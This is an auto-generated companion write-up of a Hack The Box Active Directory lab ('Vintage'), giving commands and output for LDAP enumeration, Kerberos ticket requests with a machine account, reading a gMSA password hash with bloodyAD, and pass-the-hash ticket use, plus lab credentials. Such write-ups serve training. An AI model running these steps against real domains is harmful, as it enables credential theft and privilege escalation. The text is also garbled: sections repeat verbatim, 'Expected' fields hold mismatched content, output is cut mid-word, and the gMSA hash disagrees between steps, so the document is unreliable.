# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0AD147671DC8F05C`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/Vintage/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Vintage/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon There is an ldap server in 3268, as well as a Kerberos service and a 5985winrm service. Then we can find another domain FS01.vintage.htb We can also use bloodhound to collect the information of this domain It can be found that L.BIANCHI_ADM@VINTAGE.HTB is in the domain administrator group and has administrator privileges. And GMSA01$@VINTAGE.HTB can add himself to the Administrators group Intra-domain relations: From FS01 to GMSA01, we can see that FS01 can read GMS's password Then GMS can add itself to the administrator group Then let's exploit it step by step Set the environment variable KRB5CCNAME to FS01\$.ccache to specify the cache file that the Kerberos client should use export KRB5CCNAME=FS01\$.ccache Then we finally get the credit SVC_SQL:Zer0the0ne Account C.Neri@vintage.htb successfully logged in with password Zer0the0ne Then we can use evil-winrm to get the user shell

## Concept

1,Recon There is an ldap server in 3268, as well as a Kerberos service and a 5985winrm service. Then we can find another domain FS01.vintage.htb We can also use bloodhound to collect the information of this domain It can be found that L.BIANCHI_ADM@VINTAGE.HTB is in the domain administrator group and has administrator privileges. And GMSA01$@VINTAGE.HTB can add himself to the Administrators group Intra-domain relations: From FS01 to GMSA01, we can see that FS01 can read GMS's password Then GMS can add itself to the administrator group Then let's exploit it step by step Set the environment variable KRB5CCNAME to FS01\$.ccache to specify the cache file that the Kerberos client should use export KRB5CCNAME=FS01\$.ccache Then we finally get the credit SVC_SQL:Zer0the0ne Account C.Neri@vintage.htb successfully logged in with password Zer0the0ne Then we can use evil-winrm to get the user shell

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, hashcat, impacket, bloodhound, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** Machine Information

As is common in real life Windows pentests, you will start the Vintage box with credentials for the following account: P.Rosa / Rosaisbest123

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-01-02 10:52:22Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: vintage.htb0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: vintage.htb0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49690/tcp open  msrpc         Microsoft Windows RPC
57175/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
ldapsearch -x -H ldap://{target_ip} -D "P.Rosa@vintage.htb" -w "Rosaisbest123" -b "DC=vintage,DC=htb" "(objectClass=user)" sAMAccountName memberOf

# extended LDIF
#
# LDAPv3
# base  with scope subtree
# filter: (objectClass=user)
# requesting: sAMAccountName memberOf 
#
 
# Administrator, Users, vintage.htb
dn: CN=Administrator,CN=Users,DC=vintage,DC=htb
memberOf: CN=Group Policy Creator Owners,CN=Users,DC=vintage,DC=htb
memberOf: CN=Domain Admins,CN=Users,DC=vintage,DC=htb
memberOf: CN=Enterprise Admins,CN=Users,DC=vintage,DC=htb
memberOf: CN=Schema Admins,CN=Users,DC=vintage,DC=htb
memberOf: CN=Administrators,CN=Builtin,DC=vintage,DC=htb
sAMAccountName: Administrator
 
# Guest, Users, vintage.htb
dn: CN=Guest,CN=Users,DC=vintage,DC=htb
memberOf: CN=Guests,CN=Builtin,DC=vintage,DC=htb
sAMAccountName: Guest
 
# DC01, Domain Controllers, vintage.htb
dn: CN=DC01,OU=Domain Controllers,DC=vintage,DC=htb
sAMAccountName: DC01$
 
# krbtgt, Users, vintage.htb
dn: CN=krbtgt,CN=Users,DC=vintage,DC=htb
memberOf: CN=Denied RODC Password Replication Group,CN=Users,DC=vintage,DC=htb
sAMAccountName: krbtgt
 
# gMSA01, Managed Service Accounts, vintage.htb
dn: CN=gMSA01,CN=Man

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
impacket-getTGT  -dc-ip {target_ip} vintage.htb/FS01$:fs01
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
bloodyAD --host dc01.vintage.htb -d "VINTAGE.HTB" --dc-ip {target_ip} -k get object 'GMSA01$' --attr msDS-ManagedPassword

distinguishedName: CN=gMSA01,CN=Managed Service Accounts,DC=vintage,DC=htb
msDS-ManagedPassword.NTLM: aad3b435b51404eeaad3b435b51404ee:b3a15bbdfb1c53238d4b50ea2c4d1178
msDS-ManagedPassword.B64ENCODED: cAPhluwn4ijHTUTo7liDUp19VWhIi9/YDwdTpCWVnKNzxHWm2Hl39sN8YUq3hoDfBcLp6S6QcJOnXZ426tWrk0ztluGpZlr3eWU9i6Uwgkaxkvb1ebvy6afUR+mRvtftwY1Vnr5IBKQyLT6ne3BEfEXR5P5iBy2z8brRd3lBHsDrKHNsM+Yd/OOlHS/e1gMiDkEKqZ4dyEakGx5TYviQxGH52ltp1KqT+Ls862fRRlEzwN03oCzkLYg24jvJW/2eK0aXceMgol7J4sFBY0/zAPwEJUg1PZsaqV43xWUrVl79xfcSbyeYKL0e8bKhdxNzdxPlsBcLbFmrdRdlKvE3WQ==

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
# impacket-getTGT vintage.htb/GMSA01$ -hashes aad3b435b51404eeaad3b435b51404ee:a317f224b45046c1446372c4dc06ae53

Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in GMSA01$.ccache

└─#  export KRB5CCNAME=GMSA01\$.ccache
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/Vintage/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Vintage/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
